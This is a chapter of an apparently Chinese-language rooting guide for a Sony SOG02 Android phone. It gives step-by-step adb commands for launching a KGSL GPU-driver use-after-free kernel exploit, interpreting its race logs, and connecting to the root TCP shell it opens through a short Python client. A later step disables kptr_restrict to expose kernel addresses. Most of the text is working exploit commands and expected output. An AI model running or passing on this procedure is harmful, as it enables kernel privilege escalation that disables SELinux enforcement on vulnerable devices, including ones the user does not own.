# 03 第一次拿 root

> 目标：从 shell 权限（uid=2000）变成 root（uid=0 + full capability）。
> 耗时：约 3 分钟（其中 1 分钟是等）。

---

## 3.1 推送文件

```powershell
adb push D:\sog02\fracture\src\build\sog02-58.2.C.3.127\kgsl_root_su /data/local/tmp/kgsl_root_su
adb push D:\sog02\fracture\kernelsu.ko /data/local/tmp/kernelsu.ko
adb shell "chmod 755 /data/local/tmp/kgsl_root_su"
```

验证：

```powershell
adb shell "ls -l /data/local/tmp/kgsl_root_su /data/local/tmp/kernelsu.ko"
```

预期：

```
-rwxr-xr-x 1 shell shell  74840 ... /data/local/tmp/kgsl_root_su
-rw-rw-rw- 1 shell shell 353152 ... /data/local/tmp/kernelsu.ko
```

---

## 3.2 重启手机（这一步不能跳）

exploit 利用的是 GPU 驱动的一个释放后使用（UAF）。**每跑一次会在 KGSL 池里留下约 256 MB 不回收的对象**，
池子被占满之后，后续所有尝试都会在第一阶段就 `ENOMEM` 失败。

```powershell
adb reboot
adb wait-for-device
```

等开机完成：

```powershell
do { Start-Sleep 5 } until ((adb shell getprop sys.boot_completed).Trim() -eq "1"); "boot ok"
```

**开机后还要再等 20~40 秒**。太早跑，内存还没落稳，成功率明显下降：

```powershell
Start-Sleep 30
```

> 判断手机是否"凉下来"：`adb shell "grep MemFree /proc/meminfo"`，
> 数值大于 1,500,000 kB 就差不多了。

---

## 3.3 启动 exploit（后台跑）

```powershell
adb shell "rm -f /data/local/tmp/fracture.log; nohup env ROOT_SHELL=9999 INJECT_KO=0 LATE_LOAD=0 /data/local/tmp/kgsl_root_su > /data/local/tmp/fracture.log 2>&1 < /dev/null &"
```

三个环境变量的含义：

| 变量 | 值 | 为什么 |
|---|---|---|
| `ROOT_SHELL` | `9999` | 拿 root 后起一个 TCP shell 监听 127.0.0.1:9999，后面要用它执行 `ksud` |
| `INJECT_KO` | `0` | 关掉 exploit 自带的模块加载（它会失败，见 04 章） |
| `LATE_LOAD` | `0` | 同理，关掉它自带的 late-load |

---

## 3.4 等结果（约 15~60 秒）

```powershell
Start-Sleep 45
adb shell "grep -E 'RACE WON|verified|permissive|root shell pid=|ENOMEM|not found' /data/local/tmp/fracture.log | tail -8"
```

### 成功的样子

```
[!] RACE WON (uaf gpu=7001ff000)
[!] RACE WON (uaf gpu=7001ff000)
[+] child 13233 verified uid/euid/gid/egid 0
[t] root verified +12628ms
[+] SELinux is permissive for the exploit startup (KernelSU may re-enable enforcing)
[+] root shell pid=19682 listening 127.0.0.1:9999
```

**判成功的唯一标准是最后那行 `root shell pid=... listening 127.0.0.1:9999`。**
`RACE WON` 只是必要条件，出现它但没起 root shell 依然算失败。

### 失败的样子

| 日志特征 | 含义 | 怎么办 |
|---|---|---|
| 大量 `ENOMEM` | KGSL 池被占满 | 必须重启手机，重来一遍 |
| `[-] race not won` | 竞态没赢 | 重启再来；连续两次不行看 §07 |
| `[-] task_struct not found (reclaim missed)` | 竞态赢了但内存没回收对 | 重启再来，这套 exploit 本身有概率性 |
| `[-] root child not found after 8 round(s): KGSL pool/race looks exhausted` | 池子彻底占死 | 只能重启，重试无用 |

---

## 3.5 连进 root shell 验证

### 转发端口

```powershell
adb forward tcp:9999 tcp:9999
```

> **每次 adb server 重启后 forward 都会丢**。所以这条命令要和后面的连接放一起执行。

### 用 Python 连进去执行命令

保存为 `D:\sog02\out\ask_root.py`：

```python
import socket
import sys
import time

cmds = sys.argv[1:] or [
    "id",
    "grep -E '^Cap(Inh|Prm|Eff|Bnd|Amb)' /proc/self/status",
    "getenforce",
]

s = socket.create_connection(("127.0.0.1", 9999), 10)
time.sleep(0.5)
for c in cmds:
    s.sendall(('echo "### ' + c + '"; ' + c + '\n').encode())
    time.sleep(0.4)
time.sleep(1.5)
s.settimeout(3)

buf = b""
try:
    while True:
        d = s.recv(65536)
        if not d:
            break
        buf += d
except Exception:
    pass
print(buf.decode("utf-8", "replace"))
s.close()
```

执行：

```powershell
adb forward tcp:9999 tcp:9999
python D:\sog02\out\ask_root.py
```

### 预期输出

```
~ # ### id
uid=0(root) gid=0(root) groups=0(root),1004(input),1007(log),...
~ # ### grep -E '^Cap(Inh|Prm|Eff|Bnd|Amb)' /proc/self/status
CapInh:	0000003fffffffff
CapPrm:	0000003fffffffff
CapEff:	0000003fffffffff
CapBnd:	0000003fffffffff
CapAmb:	0000003fffffffff
~ # ### getenforce
Permissive
```

**五组 capability 全是 `0000003fffffffff`** 才说明第 02 章的 4 处改动生效了。
如果 `CapEff` 是 `0000000000000000`，说明改动没打上，回 02 章重编。

> `cap_last_cap = 37`，所以低位 32 个 bit 全 1（`ffffffff`），高位只到 bit5（`3f`），
> 合起来就是 `0000003fffffffff`。

---

## 3.6 这一步到手的 root 能干什么、不能干什么

此刻你手上是一个 **uid=0 + 全 capability + SELinux Permissive** 的 TCP shell，但是：

| 能 | 不能 |
|---|---|
| 读写任意文件（除 /proc 里少数） | 改 /system（只读挂载） |
| `dd` 读块设备 | remount 任何分区 |
| 执行 `/data/adb/ksud`（需要 uid=0） | 跨重启保持（重启就没了） |

这个 shell 的 SELinux 域是 `u:r:shell:s0`（不是 `u:r:ksu:s0`），所以有些 root 专属的路径仍然进不去——
这就是下一步要加载 KernelSU 的原因。

> **注意**：这个 TCP shell 是 `mksh` 交互式，但它**不是** restricted shell，带 `/` 的命令能正常执行。
> 如果你看到 `xxx: restricted`，说明用的是别的二进制，回 02 章检查是不是编错了。

---

## 3.7 一个顺手能做的好事：把 kptr_restrict 关掉

```powershell
adb forward tcp:9999 tcp:9999
python D:\sog02\out\ask_root.py "echo 0 > /proc/sys/kernel/kptr_restrict; head -2 /proc/kallsyms"
```

预期能看到真地址：

```
ffffff9f54c80000 t _head
ffffff9f54c80000 T _text
```

这个在你要做内核分析时有用（比如算 KASLR 基址）。不做也不影响后续步骤。

---

## 本章检查清单

- [ ] 推送后两个文件都在 `/data/local/tmp/`
- [ ] 跑之前重启过手机并等了 30 秒
- [ ] 日志出现 `root shell pid=... listening 127.0.0.1:9999`
- [ ] `ask_root.py` 返回 `uid=0`
- [ ] 五组 `Cap*` 全是 `0000003fffffffff`
- [ ] `getenforce` 是 `Permissive`
